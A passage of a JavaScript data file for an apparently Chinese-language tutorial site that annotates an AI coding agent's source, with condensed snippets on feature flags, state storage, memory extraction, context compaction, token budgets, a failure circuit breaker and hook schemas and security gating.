// Dead code elimination: conditional import for ant-only tools
const SleepTool = feature('PROACTIVE') || feature('KAIROS')
  ? require('./tools/SleepTool/SleepTool.js').SleepTool
  : null
const cronTools = feature('AGENT_TRIGGERS')
  ? [ require('./tools/ScheduleCronTool/CronCreateTool.js').CronCreateTool,
      require('./tools/ScheduleCronTool/CronDeleteTool.js').CronDeleteTool ]
  : []   // 开关关闭 -> 空数组, 对应工具代码不存在于构建产物`
            },
            {
                path: "src/services/analytics/growthbook.ts", line: "getFeatureValue_CACHED_MAY_BE_STALE",
                role: "运行时开关：GrowthBook 实验框架，函数名直白声明「读缓存、可能已过时」，同步非阻塞，支持不重新部署就灰度切换。",
                symbols: ["getFeatureValue_CACHED_MAY_BE_STALE()", "getDynamicConfig_CACHED_MAY_BE_STALE()", "onGrowthBookRefresh()", "setupPeriodicGrowthBookRefresh()"],
                loc: "src/services/analytics/growthbook.ts · 运行时灰度（真实源码节选）",
                snippet: `// 来源: src/services/analytics/growthbook.ts —— 运行时开关, 同步读缓存
// 函数名即文档: 值来自缓存, 可能已过时, 非阻塞
export function getFeatureValue_CACHED_MAY_BE_STALE<T>(feature: string, defaultValue: T): T {
  // 同步读 GrowthBook 磁盘缓存, 不阻塞启动; 命中则返回, 否则用默认值
  // ...(去重 exposure 日志, 热路径如渲染循环里反复调用也安全)
}

// 旧 API 标注 deprecated, 统一收敛到非阻塞实现
export function getFeatureValue_CACHED_WITH_REFRESH<T>(feature, defaultValue, _ms): T {
  return getFeatureValue_CACHED_MAY_BE_STALE(feature, defaultValue)
}`
            }
        ]
    },
    "state-store": {
        note: "整个 store 只有 34 行：Updater 函数 (prev)=>next、Object.is 引用相等检查、subscribe 返回取消订阅清理函数，极简却避免竞态与内存泄漏。",
        files: [
            {
                path: "src/state/store.ts", line: "L1-L34（全文）",
                role: "不可变状态存储底座：灵感来自 Zustand，setState 接收 (prev)=>next、用 Object.is 比较引用决定是否通知，Set 去重监听器，subscribe 返回 cleanup。",
                symbols: ["createStore()", "Store<T>", "setState", "subscribe", "Object.is"],
                loc: "src/state/store.ts · createStore（真实源码全文）",
                snippet: `// 来源: src/state/store.ts —— 极简不可变 Store(全文 34 行)
type Listener = () => void
type OnChange<T> = (args: { newState: T; oldState: T }) => void

export type Store<T> = {
  getState: () => T
  setState: (updater: (prev: T) => T) => void    // 接收 (prev)=>next 函数
  subscribe: (listener: Listener) => () => void   // 返回取消订阅的清理函数
}

export function createStore<T>(initialState: T, onChange?: OnChange<T>): Store<T> {
  let state = initialState
  const listeners = new Set<Listener>()           // Set 自动去重
  return {
    getState: () => state,
    setState: (updater) => {
      const prev = state
      const next = updater(prev)                   // 调用者返回全新对象
      if (Object.is(next, prev)) return            // 引用相等 -> 不通知
      state = next
      onChange?.({ newState: next, oldState: prev })
      for (const listener of listeners) listener()  // 通知所有订阅者
    },
    subscribe: (listener) => {
      listeners.add(listener)
      return () => listeners.delete(listener)       // cleanup 模式
    },
  }
}`
            }
        ]
    },
    "memory-types": {
        note: "闭合四类型分类系统（user/feedback/project/reference），核心原则：只保存「无法从当前项目状态推导」的信息。",
        files: [
            {
                path: "src/memdir/memoryTypes.ts", line: "MEMORY_TYPES / WHAT_NOT_TO_SAVE_SECTION",
                role: "记忆类型分类学：MEMORY_TYPES 闭合枚举 + parseMemoryType 严格校验(未知类型优雅降级)，并用 WHAT_NOT_TO_SAVE_SECTION 明确排除可推导信息。",
                symbols: ["MEMORY_TYPES", "MemoryType", "parseMemoryType()", "WHAT_NOT_TO_SAVE_SECTION", "TYPES_SECTION_INDIVIDUAL"],
                loc: "src/memdir/memoryTypes.ts · MEMORY_TYPES + 排除项（真实源码节选）",
                snippet: `// 来源: src/memdir/memoryTypes.ts —— 闭合四类型 + 黄金法则
export const MEMORY_TYPES = ['user', 'feedback', 'project', 'reference'] as const
export type MemoryType = (typeof MEMORY_TYPES)[number]   // 严格闭合枚举

// 无效/缺失值返回 undefined: 老文件无 type 字段仍可用, 未知类型优雅降级
export function parseMemoryType(raw: unknown): MemoryType | undefined {
  if (typeof raw !== 'string') return undefined
  return MEMORY_TYPES.find(t => t === raw)
}

// ## What NOT to save —— 这些都可从当前项目状态实时重新获取
export const WHAT_NOT_TO_SAVE_SECTION = [
  '- 代码模式/约定/架构/文件路径/项目结构 —— 读当前项目即可得',
  '- Git 历史与谁改了什么 —— git log / git blame 是权威',
  '- 调试解决方案/修复配方 —— 修复在代码里, 上下文在 commit message',
  '- 已写进 CLAUDE.md 的任何内容',
  '- 临时任务细节: 进行中工作/临时状态/当前对话上下文',
]`
            }
        ]
    },
    "memory-format": {
        note: "每条记忆是带 YAML frontmatter 的独立 Markdown，MEMORY.md 充当索引，双重容量保护：先按行截断(200)再按字节截断(25KB)。",
        files: [
            {
                path: "src/memdir/memdir.ts", line: "ENTRYPOINT_NAME / truncateEntrypointContent",
                role: "记忆文件格式与索引：定义 MEMORY.md 入口与行/字节上限，truncateEntrypointContent 先行截断(自然边界)再在最后换行处字节截断，超限追加警告。",
                symbols: ["ENTRYPOINT_NAME", "MAX_ENTRYPOINT_LINES", "MAX_ENTRYPOINT_BYTES", "truncateEntrypointContent()", "EntrypointTruncation"],
                loc: "src/memdir/memdir.ts · 容量保护（真实源码节选）",
                snippet: `// 来源: src/memdir/memdir.ts —— MEMORY.md 索引 + 双重容量保护
export const ENTRYPOINT_NAME = 'MEMORY.md'
export const MAX_ENTRYPOINT_LINES = 200
export const MAX_ENTRYPOINT_BYTES = 25_000   // ~125 字符/行, 防长行索引绕过行上限

export function truncateEntrypointContent(raw: string): EntrypointTruncation {
  const trimmed = raw.trim()
  const contentLines = trimmed.split(String.fromCharCode(10))
  const lineCount = contentLines.length
  const byteCount = trimmed.length
  const wasLineTruncated = lineCount > MAX_ENTRYPOINT_LINES   // ① 行上限
  const wasByteTruncated = byteCount > MAX_ENTRYPOINT_BYTES   // ② 字节上限(查原始大小)
  if (!wasLineTruncated && !wasByteTruncated) return { content: trimmed }
  // ...先行截断(自然边界), 再在最后一个换行处字节截断, 不切到半行; 末尾追加警告
}`
            },
            {
                path: "src/memdir/memoryTypes.ts", line: "MEMORY_FRONTMATTER_EXAMPLE",
                role: "frontmatter 格式范例：name/description/type 三字段(type 必须是四类之一)，是记忆文件正文结构的模板来源。",
                symbols: ["MEMORY_FRONTMATTER_EXAMPLE", "MEMORY_TYPES"],
                loc: "src/memdir/memoryTypes.ts · MEMORY_FRONTMATTER_EXAMPLE（真实源码节选）",
                snippet: `// 来源: src/memdir/memoryTypes.ts —— 记忆文件 frontmatter 模板
export const MEMORY_FRONTMATTER_EXAMPLE = [
  'fence: markdown',                  // 实为三反引号围栏, 此处文字化
  '---',
  'name: {{memory name}}',
  'description: {{一行相关性描述 —— 未来对话据此判定相关性, 要具体}}',
  'type: {{user, feedback, project, reference}}',   // 必须是四类之一(严格校验)
  '---',
  '',
  '{{正文 —— feedback/project 类型按: 规则/事实, 然后 Why: 与 How to apply: 两行}}',
  'fence-end',
]`
            },
            {
                path: "src/memdir/paths.ts",
                role: "记忆目录路径解析：getAutoMemPath 等给出按 sanitized git-root 组织的记忆目录，路径校验复用配置系统安全策略。",
                symbols: ["getAutoMemPath()", "isAutoMemoryEnabled()"]
            }
        ]
    },
    "memory-extraction": {
        note: "对话结束(无 tool_use)时由 handleStopHooks 触发 Fork 后台提取；节流计数器攒够轮次才提取，主 agent 本轮已写记忆则跳过避免重复。",
        files: [
            {
                path: "src/services/extractMemories/extractMemories.ts", line: "initExtractMemories / createAutoMemCanUseTool",
                role: "自动记忆提取：闭包维护 turnsSinceLastExtraction 节流(默认 tengu_bramble_lintel=1)，trailing 提取跳过节流；预注入记忆清单省一轮 ls；最小权限白名单约束后台 agent。",
                symbols: ["initExtractMemories()", "createAutoMemCanUseTool()", "runForkedAgent()", "turnsSinceLastExtraction", "formatMemoryManifest()"],
                loc: "src/services/extractMemories/extractMemories.ts · 节流 + Fork（真实结构精简）",
                snippet: `// 来源: src/services/extractMemories/extractMemories.ts —— Fork 后台提取
async function runExtraction({ context, isTrailingRun }) {
  // 互斥: 主 agent 本轮已主动写记忆 -> 后台跳过
  if (mainAgentWroteMemoryThisTurn) {
    logEvent('tengu_extract_memories_skipped_direct_write'); return
  }
  const canUseTool = createAutoMemCanUseTool(memoryDir)   // 最小权限白名单
  const cacheSafeParams = createCacheSafeParams(context)  // 命中父级提示缓存

  // 节流: 攒够 N 个有效轮次才提取; trailing(已完成工作)跳过节流
  if (!isTrailingRun) {
    turnsSinceLastExtraction++
    if (turnsSinceLastExtraction <
        (getFeatureValue_CACHED_MAY_BE_STALE('tengu_bramble_lintel', null) ?? 1)) return
  }
  turnsSinceLastExtraction = 0

  // 预注入记忆目录清单(省一轮 ls), 放在节流闸门后避免被跳过的轮次白扫
  const existingMemories = formatMemoryManifest(await scanMemoryFiles(memoryDir, ...))
  const result = await runForkedAgent({              // Fork 后台子 agent
    promptMessages: [createUserMessage({ content: userPrompt })],
    cacheSafeParams, canUseTool, forkLabel: 'extract_memories',
  })
}`
            }
        ]
    },
    "cache-aware-memory": {
        note: "后台提取记忆时继承父级 renderedSystemPrompt 等「缓存安全参数」，前缀逐字节一致 → 命中 API 侧 prompt cache，只为输出 token 付费。",
        files: [
            {
                path: "src/utils/forkedAgent.ts", line: "CacheSafeParams / createCacheSafeParams / runForkedAgent",
                role: "缓存感知的 Fork 架构：CacheSafeParams 打包系统提示/上下文/工具上下文/消息前缀(必须与父对话一致才命中缓存)，工具列表是缓存 key 的一部分，差异只能放运行时 canUseTool。",
                symbols: ["CacheSafeParams", "createCacheSafeParams()", "runForkedAgent()", "saveCacheSafeParams()", "getLastCacheSafeParams()"],
                loc: "src/utils/forkedAgent.ts · CacheSafeParams（真实源码节选）",
                snippet: `// 来源: src/utils/forkedAgent.ts —— 缓存感知的共享参数
export type CacheSafeParams = {
  systemPrompt: SystemPrompt              // 必须与父级一致才命中缓存
  userContext: { [k: string]: string }   // 前置到消息, 影响缓存
  systemContext: { [k: string]: string } // 追加到系统提示, 影响缓存
  toolUseContext: ToolUseContext          // 含 tools/model 等(工具列表是缓存 key 一部分)
  forkContextMessages: Message[]          // 父对话消息前缀, 用于共享提示缓存
}

export function createCacheSafeParams(context: REPLHookContext): CacheSafeParams {
  return {
    systemPrompt: context.systemPrompt,   // 提取的前缀与主对话逐字节相同
    // ...userContext / systemContext / toolUseContext / forkContextMessages
  }
}
// 关键约束: 工具列表是 API 缓存 key 的一部分 -> fork 必须用相同工具列表,
// 差异化只能放运行时 canUseTool 回调里过滤(接口一致, 行为可变)`
            }
        ]
    }
};

// ==================== 模块五 · 上下文管理（context）====================
// 知识点 key 与 data.js 的 KNOWLEDGE_DATA.context.topics 一致：
//   context-window / four-level-compaction / compaction-prompt / token-budget / circuit-breaker
// 路径与符号忠实于 claude-code-analysis-main/src，源码段落取真实节选并精简。
window.SOURCE_MAP.context = {
    "context-window": {
        note: "有效窗口不是模型总窗口，要先扣掉系统提示、工具定义与给摘要预留的输出 token。",
        files: [
            {
                path: "src/utils/context.ts", line: "MODEL_CONTEXT_WINDOW_DEFAULT / getContextWindowForModel",
                role: "解析模型上下文窗口：默认 200k，1M 模型走 [1m] 检测；并提供按用量算占比的工具函数。",
                symbols: ["MODEL_CONTEXT_WINDOW_DEFAULT", "getContextWindowForModel", "calculateContextPercentages"],
                loc: "src/utils/context.ts · 窗口常量与解析（真实源码节选）",
                snippet: `// 来源: src/utils/context.ts
// Model context window size (200k tokens for all models right now)
export const MODEL_CONTEXT_WINDOW_DEFAULT = 200_000

// Maximum output tokens for compact operations
export const COMPACT_MAX_OUTPUT_TOKENS = 20_000

export function getContextWindowForModel(model, betas) {
  // ant-only 环境变量可覆盖（用于本地决策封顶有效窗口）
  if (process.env.USER_TYPE === 'ant' && process.env.CLAUDE_CODE_MAX_CONTEXT_TOKENS) { /* parseInt 覆盖 */ }
  if (has1mContext(model)) return 1_000_000      // [1m] 后缀显式开启
  const cap = getModelCapability(model)
  if (cap?.max_input_tokens && cap.max_input_tokens >= 100_000) return cap.max_input_tokens
  return MODEL_CONTEXT_WINDOW_DEFAULT            // 兜底 200k
}`
            },
            {
                path: "src/services/compact/autoCompact.ts", line: "getEffectiveContextWindowSize",
                role: "把总窗口换算成「对话可承载量」：总窗口 − min(模型最大输出, 20k) 的输出预留。",
                symbols: ["getEffectiveContextWindowSize", "MAX_OUTPUT_TOKENS_FOR_SUMMARY"],
                loc: "src/services/compact/autoCompact.ts · getEffectiveContextWindowSize（真实源码节选）",
                snippet: `// 来源: src/services/compact/autoCompact.ts
// Reserve this many tokens for output during compaction
// Based on p99.99 of compact summary output being 17,387 tokens.
const MAX_OUTPUT_TOKENS_FOR_SUMMARY = 20_000

// Returns the context window size minus the max output tokens for the model
export function getEffectiveContextWindowSize(model) {
  const reservedTokensForSummary = Math.min(
    getMaxOutputTokensForModel(model),
    MAX_OUTPUT_TOKENS_FOR_SUMMARY,
  )
  let contextWindow = getContextWindowForModel(model, getSdkBetas())
  // CLAUDE_CODE_AUTO_COMPACT_WINDOW 可进一步收窄（测试用）
  return contextWindow - reservedTokensForSummary
}`
            }
        ]
    },
    "four-level-compaction": {
        note: "压缩不是一招：先零成本裁剪、再时间触发的无 LLM 微压缩，最后才用 LLM 全量摘要兜底。",
        files: [
            {
                path: "src/services/compact/microCompact.ts", line: "TIME_BASED_MC_CLEARED_MESSAGE / COMPACTABLE_TOOLS",
                role: "低成本层：把旧工具结果替换成清除标记（无 LLM），只针对可压缩工具，保留消息链仅释放 token。",
                symbols: ["TIME_BASED_MC_CLEARED_MESSAGE", "COMPACTABLE_TOOLS"],
                loc: "src/services/compact/microCompact.ts · 清除标记与可压缩工具（真实源码节选）",
                snippet: `// 来源: src/services/compact/microCompact.ts
// 把旧工具结果替换为此标记 —— 无 LLM，标记清除，成本接近 0
export const TIME_BASED_MC_CLEARED_MESSAGE = '[Old tool result content cleared]'

const IMAGE_MAX_TOKEN_SIZE = 2000

// 只压缩这些工具的结果（读文件 / Shell / 搜索 / 抓取 / 编辑写入）
const COMPACTABLE_TOOLS = new Set([
  FILE_READ_TOOL_NAME, ...SHELL_TOOL_NAMES, GREP_TOOL_NAME, GLOB_TOOL_NAME,
  WEB_SEARCH_TOOL_NAME, WEB_FETCH_TOOL_NAME, FILE_EDIT_TOOL_NAME, FILE_WRITE_TOOL_NAME,
])`
            },
            {
                path: "src/services/compact/autoCompact.ts", line: "shouldAutoCompact",
                role: "兜底层：估算当前 token，超阈值（有效窗口 − 缓冲）才触发完整 LLM 全量摘要。",
                symbols: ["shouldAutoCompact", "getAutoCompactThreshold", "tokenCountWithEstimation"],
                loc: "src/services/compact/autoCompact.ts · shouldAutoCompact（真实源码节选）",
                snippet: `// 来源: src/services/compact/autoCompact.ts
export async function shouldAutoCompact(messages, model, querySource, snipTokensFreed = 0) {
  // forked agent 递归守卫：session_memory / compact 直接跳过
  if (querySource === 'session_memory' || querySource === 'compact') return false
  if (!isAutoCompactEnabled()) return false

  const tokenCount = tokenCountWithEstimation(messages) - snipTokensFreed
  const threshold = getAutoCompactThreshold(model)        // 有效窗口 − 13k 缓冲
  const { isAboveAutoCompactThreshold } = calculateTokenWarningState(tokenCount, model)
  return isAboveAutoCompactThreshold                       // 超阈值 -> 触发全量摘要
}`
            },
            {
                path: "src/services/compact/compact.ts",
                role: "全量压缩的实际执行者：被 autoCompactIfNeeded 调用，跑受限 forked agent 生成摘要并替换历史。",
                symbols: ["compactConversation", "CompactionResult"]
            }
        ]
    },
    "compaction-prompt": {
        note: "压缩质量靠提示工程：禁工具前导 + 双阶段 XML 输出（analysis 丢弃 / summary 保留）+ 9 章节结构。",
        files: [
            {
                path: "src/services/compact/prompt.ts", line: "NO_TOOLS_PREAMBLE / BASE_COMPACT_PROMPT",
                role: "压缩提示模板：强制纯文本（防工具调用浪费唯一一轮），要求输出 analysis 草稿 + summary 正式摘要的 9 个章节。",
                symbols: ["NO_TOOLS_PREAMBLE", "BASE_COMPACT_PROMPT", "getCompactPrompt"],
                loc: "src/services/compact/prompt.ts · 提示前导与摘要章节（真实源码节选）",
                snippet: `// 来源: src/services/compact/prompt.ts
// 压缩跑在受限 fork agent（maxTurns:1），一旦尝试工具调用就会被拒、浪费唯一一轮
const NO_TOOLS_PREAMBLE = 'CRITICAL: Respond with TEXT ONLY. Do NOT call any tools.\\n' +
  '- Tool calls will be REJECTED and will waste your only turn.\\n' +
  '- Your entire response must be plain text: an <analysis> block followed by a <summary> block.'

// summary 须包含 9 个结构化章节（BASE_COMPACT_PROMPT 节选）
//   1. Primary Request and Intent   用户的显式请求与意图
//   2. Key Technical Concepts       关键技术概念
//   3. Files and Code Sections      涉及的文件与代码片段
//   4. Errors and fixes             遇到的错误及修复
//   5. Problem Solving              已解决/进行中的问题
//   6. All user messages            所有非工具结果的用户消息
//   7. Pending Tasks                待办任务
//   8. Current Work                 当前工作
//   9. Optional Next Step           下一步（须与最近请求一致）
export function getCompactPrompt(customInstructions) {
  let prompt = NO_TOOLS_PREAMBLE + BASE_COMPACT_PROMPT
  return prompt + NO_TOOLS_TRAILER     // 末尾再次提醒：不要调用工具
}`
            },
            {
                path: "src/services/compact/prompt.ts", line: "formatCompactSummary",
                role: "后处理：剥掉 <analysis> 思考草稿（省 token），提取 <summary> 正文进新上下文。",
                symbols: ["formatCompactSummary", "getCompactUserSummaryMessage"],
                loc: "src/services/compact/prompt.ts · formatCompactSummary（真实源码节选）",
                snippet: `// 来源: src/services/compact/prompt.ts
export function formatCompactSummary(summary) {
  let formattedSummary = summary
  // 丢弃 analysis 草稿 —— 它提升摘要质量但写完后无信息价值
  formattedSummary = formattedSummary.replace(/<analysis>[\\s\\S]*?<\\/analysis>/, '')
  // 提取 summary，换成可读的章节标题
  const summaryMatch = formattedSummary.match(/<summary>([\\s\\S]*?)<\\/summary>/)
  if (summaryMatch) {
    const content = summaryMatch[1] || ''
    formattedSummary = formattedSummary.replace(/<summary>[\\s\\S]*?<\\/summary>/, 'Summary:\\n' + content.trim())
  }
  return formattedSummary.trim()
}`
            }
        ]
    },
    "token-budget": {
        note: "多档阈值：警告/错误/自动压缩/阻塞各有独立缓冲，逼近时分级预警并触发对应处理。",
        files: [
            {
                path: "src/services/compact/autoCompact.ts", line: "calculateTokenWarningState",
                role: "预算追踪核心：用四种缓冲常量算出剩余百分比与各档布尔标志（警告/错误/压缩/阻塞）。",
                symbols: ["calculateTokenWarningState", "AUTOCOMPACT_BUFFER_TOKENS", "WARNING_THRESHOLD_BUFFER_TOKENS", "ERROR_THRESHOLD_BUFFER_TOKENS", "MANUAL_COMPACT_BUFFER_TOKENS"],
                loc: "src/services/compact/autoCompact.ts · 阈值缓冲与 calculateTokenWarningState（真实源码节选）",
                snippet: `// 来源: src/services/compact/autoCompact.ts
export const AUTOCOMPACT_BUFFER_TOKENS = 13_000        // 压缩触发缓冲
export const WARNING_THRESHOLD_BUFFER_TOKENS = 20_000  // 警告缓冲
export const ERROR_THRESHOLD_BUFFER_TOKENS = 20_000    // 错误缓冲
export const MANUAL_COMPACT_BUFFER_TOKENS = 3_000      // 阻塞缓冲

export function calculateTokenWarningState(tokenUsage, model) {
  const threshold = isAutoCompactEnabled() ? getAutoCompactThreshold(model)
                                           : getEffectiveContextWindowSize(model)
  const percentLeft = Math.max(0, Math.round(((threshold - tokenUsage) / threshold) * 100))
  const warningThreshold = threshold - WARNING_THRESHOLD_BUFFER_TOKENS
  const errorThreshold   = threshold - ERROR_THRESHOLD_BUFFER_TOKENS
  const blockingLimit    = getEffectiveContextWindowSize(model) - MANUAL_COMPACT_BUFFER_TOKENS
  return {
    percentLeft,
    isAboveWarningThreshold:     tokenUsage >= warningThreshold,   // 黄
    isAboveErrorThreshold:       tokenUsage >= errorThreshold,     // 红
    isAboveAutoCompactThreshold: isAutoCompactEnabled() && tokenUsage >= getAutoCompactThreshold(model),
    isAtBlockingLimit:           tokenUsage >= blockingLimit,      // 阻塞
  }
}`
            },
            {
                path: "src/services/compact/autoCompact.ts", line: "getAutoCompactThreshold",
                role: "自动压缩阈值 = 有效窗口 − 13k；支持 CLAUDE_AUTOCOMPACT_PCT_OVERRIDE 百分比覆盖（测试用）。",
                symbols: ["getAutoCompactThreshold", "isAutoCompactEnabled"]
            }
        ]
    },
    "circuit-breaker": {
        note: "断路器：连续压缩失败达 3 次就停发，避免「出错-重试」死循环白白浪费 API 调用。",
        files: [
            {
                path: "src/services/compact/autoCompact.ts", line: "MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES / autoCompactIfNeeded",
                role: "熔断主体：跟踪 consecutiveFailures，达阈值直接跳过；成功清零、失败 +1 向上层回传。",
                symbols: ["MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES", "autoCompactIfNeeded", "AutoCompactTrackingState"],
                loc: "src/services/compact/autoCompact.ts · 断路器与 autoCompactIfNeeded（真实源码节选）",
                snippet: `// 来源: src/services/compact/autoCompact.ts
// Stop trying autocompact after this many consecutive failures.
// BQ 2026-03-10: 1,279 sessions had 50+ consecutive failures (up to 3,272)
// in a single session, wasting ~250K API calls/day globally.
const MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES = 3

export type AutoCompactTrackingState = {
  // Consecutive autocompact failures. Reset on success.
  consecutiveFailures?: number
}

export async function autoCompactIfNeeded(messages, toolUseContext, cacheSafeParams, querySource, tracking) {
  // 熔断：连续失败达阈值就直接跳过，不再尝试
  if (tracking?.consecutiveFailures !== undefined &&
      tracking.consecutiveFailures >= MAX_CONSECUTIVE_AUTOCOMPACT_FAILURES) {
    return { wasCompacted: false }
  }
  try {
    const compactionResult = await compactConversation(messages, toolUseContext, /* ... */)
    return { wasCompacted: true, compactionResult, consecutiveFailures: 0 }  // 成功清零
  } catch (error) {
    const nextFailures = (tracking?.consecutiveFailures ?? 0) + 1             // 失败 +1
    return { wasCompacted: false, consecutiveFailures: nextFailures }
  }
}`
            }
        ]
    }
};

// ==================== 模块六 · 钩子系统（hooks）====================
// 知识点 key 与 data.js 的 hooks.topics 一致：
//   hook-types / lifecycle-events / hook-response / hook-security
window.SOURCE_MAP.hooks = {
    "hook-types": {
        note: "四种可持久化钩子用 type 字段做 discriminated union；FunctionHook(callback) 仅运行时存在不可序列化。",
        files: [
            {
                path: "src/schemas/hooks.ts", line: "HookCommandSchema / buildHookSchemas",
                role: "钩子类型契约：z.discriminatedUnion('type') 区分 command/prompt/agent/http 四种可写入 settings.json 的钩子。",
                symbols: ["HookCommandSchema", "z.discriminatedUnion", "BashCommandHookSchema", "PromptHookSchema", "AgentHookSchema", "HttpHookSchema"],
                loc: "src/schemas/hooks.ts · HookCommandSchema（真实源码节选）",
                snippet: `// 来源: src/schemas/hooks.ts
// 四种可持久化钩子，用 type 字段做判别联合（discriminated union）
export const HookCommandSchema = lazySchema(() => {
  const { BashCommandHookSchema, PromptHookSchema, AgentHookSchema, HttpHookSchema } = buildHookSchemas()
  return z.discriminatedUnion('type', [
    BashCommandHookSchema,   // type:'command'  Shell 命令（可带 timeout/once/async）
    PromptHookSchema,        // type:'prompt'   LLM 单步评估（可指定 model）
    AgentHookSchema,         // type:'agent'    LLM 多步对抗性验证
    HttpHookSchema,          // type:'http'     POST 到 URL（allowedEnvVars 白名单）
  ])
})
// 推导类型：第五种 callback(FunctionHook) 不在此处 —— 它是 TS 回调，不能持久化为 JSON
export type HookCommand = z.infer<ReturnType<typeof HookCommandSchema>>
export type BashCommandHook = Extract<HookCommand, { type: 'command' }>`
            },
            {
                path: "src/schemas/hooks.ts", line: "HookMatcherSchema / HooksSchema",
                role: "钩子配置组织：matcher（如工具名 Write）+ hooks 数组，HooksSchema 按事件名建 partialRecord。",
                symbols: ["HookMatcherSchema", "HooksSchema", "IfConditionSchema"]
            }
        ]
    },
    "lifecycle-events": {
        note: "HOOK_EVENTS 是常量数组，定义所有可挂载的生命周期事件，覆盖工具/用户/会话/子代理/压缩/权限/配置等节点。",
        files: [
            {
                path: "src/entrypoints/sdk/coreTypes.ts", line: "HOOK_EVENTS",
                role: "生命周期事件的唯一真相源：导出 HOOK_EVENTS 常量数组（27 项），HooksSchema 与 isHookEvent 都基于它。",
                symbols: ["HOOK_EVENTS", "HookEvent"],
                loc: "src/entrypoints/sdk/coreTypes.ts · HOOK_EVENTS（真实源码节选）",
                snippet: `// 来源: src/entrypoints/sdk/coreTypes.ts
export const HOOK_EVENTS = [
  'PreToolUse', 'PostToolUse', 'PostToolUseFailure',   // 工具调用：前拦截 / 后审计 / 失败诊断
  'Notification', 'UserPromptSubmit',                  // 用户交互：通知 / 改写或阻止用户消息
  'SessionStart', 'SessionEnd', 'Stop', 'StopFailure', // 会话管理：起 / 止 / 强制继续 / 错误上报
  'SubagentStart', 'SubagentStop',                     // 子代理：启动监控 / 结果验证
  'PreCompact', 'PostCompact',                         // 压缩：自定义指令 / 质量检查
  'PermissionRequest', 'PermissionDenied',             // 权限：自动审批 / 替代建议
  'Setup', 'TeammateIdle', 'TaskCreated', 'TaskCompleted',   // 初始化 / 协作 / 任务
  'Elicitation', 'ElicitationResult',                  // MCP 交互：请求输入 / 输入结果
  'ConfigChange',                                      // 配置：变更审计
  'WorktreeCreate', 'WorktreeRemove',                  // 环境：工作树创建 / 移除
  'InstructionsLoaded', 'CwdChanged', 'FileChanged',   // 指令加载 / 目录变更 / 文件变更
] as const`
            },
            {
                path: "src/types/hooks.ts", line: "isHookEvent",
                role: "运行时事件校验：用 HOOK_EVENTS.includes 把任意字符串收窄为合法 HookEvent 类型。",
                symbols: ["isHookEvent", "HOOK_EVENTS"]
            }
        ]
    },
    "hook-response": {
        note: "钩子输出是结构化 JSON 而非纯文本：可批准/阻断、改写工具输入、注入上下文，并按事件给特定结构化输出。",
        files: [
            {
                path: "src/types/hooks.ts", line: "syncHookResponseSchema",
                role: "同步钩子响应协议：顶层 continue/decision/reason 等通用字段 + hookSpecificOutput 按事件判别的特定输出（改输入/注入上下文/覆写 MCP 输出）。",
                symbols: ["syncHookResponseSchema", "hookSpecificOutput", "hookJSONOutputSchema"],
                loc: "src/types/hooks.ts · syncHookResponseSchema（真实源码节选）",
                snippet: `// 来源: src/types/hooks.ts
export const syncHookResponseSchema = lazySchema(() => z.object({
  continue:       z.boolean().optional(),    // false -> 助手停止继续
  suppressOutput: z.boolean().optional(),    // 隐藏 stdout 不进 transcript
  stopReason:     z.string().optional(),     // continue=false 时展示
  decision:       z.enum(['approve', 'block']).optional(),  // 顶层决策
  reason:         z.string().optional(),
  systemMessage:  z.string().optional(),     // 展示给用户的告警
  // 事件特定结构化输出：以 hookEventName 判别目标事件
  hookSpecificOutput: z.union([
    z.object({ hookEventName: z.literal('PreToolUse'),
      permissionDecision: permissionBehaviorSchema().optional(),
      updatedInput: z.record(z.string(), z.unknown()).optional(),   // 改写工具输入
      additionalContext: z.string().optional() }),                  // 注入上下文
    z.object({ hookEventName: z.literal('UserPromptSubmit'),
      additionalContext: z.string().optional() }),
    z.object({ hookEventName: z.literal('PostToolUse'),
      updatedMCPToolOutput: z.unknown().optional() }),              // 覆写 MCP 输出
  ]).optional(),
}))`
            },
            {
                path: "src/types/hooks.ts", line: "HookResult.outcome / AggregatedHookResult",
                role: "聚合执行结果：每个钩子产出 outcome（success/blocking/non_blocking_error/cancelled），多钩子合并为 AggregatedHookResult。",
                symbols: ["HookResult", "AggregatedHookResult", "isSyncHookJSONOutput", "isAsyncHookJSONOutput"],
                loc: "src/types/hooks.ts · HookResult（真实源码节选）",
                snippet: `// 来源: src/types/hooks.ts
export type HookResult = {
  message?: Message
  blockingError?: HookBlockingError
  outcome: 'success' | 'blocking' | 'non_blocking_error' | 'cancelled'  // 四种结果
  preventContinuation?: boolean
  permissionBehavior?: 'ask' | 'deny' | 'allow' | 'passthrough'
  additionalContext?: string                  // 注入主循环的额外上下文
  updatedInput?: Record<string, unknown>      // 被钩子改写后的工具输入
  updatedMCPToolOutput?: unknown              // 被钩子覆写的 MCP 输出
}
// 异步钩子用 { async: true } 判别；isAsyncHookJSONOutput 区分同步/异步响应`
            }
        ]
    },
    "hook-security": {
        note: "三层纵深防御：全局禁用开关 → 工作区信任检查（防供应链注入）→ 仅托管钩子模式；外加进程隔离与超时。",
        files: [
            {
                path: "src/utils/hooks.ts", line: "executeHooks",
                role: "钩子执行的安全门禁：进入即依次过 disableAllHooks / CLAUDE_CODE_SIMPLE / 工作区信任三道关，再取匹配钩子执行。",
                symbols: ["executeHooks", "shouldDisableAllHooksIncludingManaged", "shouldSkipHookDueToTrust", "getMatchingHooks", "TOOL_HOOK_EXECUTION_TIMEOUT_MS"],
                loc: "src/utils/hooks.ts · executeHooks 安全门禁（真实源码节选）",
                snippet: `// 来源: src/utils/hooks.ts
async function* executeHooks({ hookInput, toolUseID, timeoutMs = TOOL_HOOK_EXECUTION_TIMEOUT_MS, toolUseContext }) {
  // 第 1 层：全局禁用开关（含托管钩子）—— 企业策略终极急停
  if (shouldDisableAllHooksIncludingManaged()) return
  // 第 0 层：SDK 简化模式直接跳过钩子
  if (isEnvTruthy(process.env.CLAUDE_CODE_SIMPLE)) return

  const hookEvent = hookInput.hook_event_name
  // 第 2 层：SECURITY —— 交互模式下所有钩子都要求工作区已被信任
  // 防止克隆的第三方仓库 .claude/settings.json 注入恶意钩子（RCE / 供应链攻击）
  if (shouldSkipHookDueToTrust()) {
    logForDebugging('Skipping hook execution - workspace trust not accepted')
    return
  }
  const sessionId = toolUseContext?.agentId ?? getSessionId()
  // 第 3 层：getMatchingHooks 内部按 shouldAllowManagedHooksOnly() 过滤项目级钩子
  const matchingHooks = await getMatchingHooks(appState, sessionId, hookEvent, hookInput, /* tools */)
  if (matchingHooks.length === 0) return
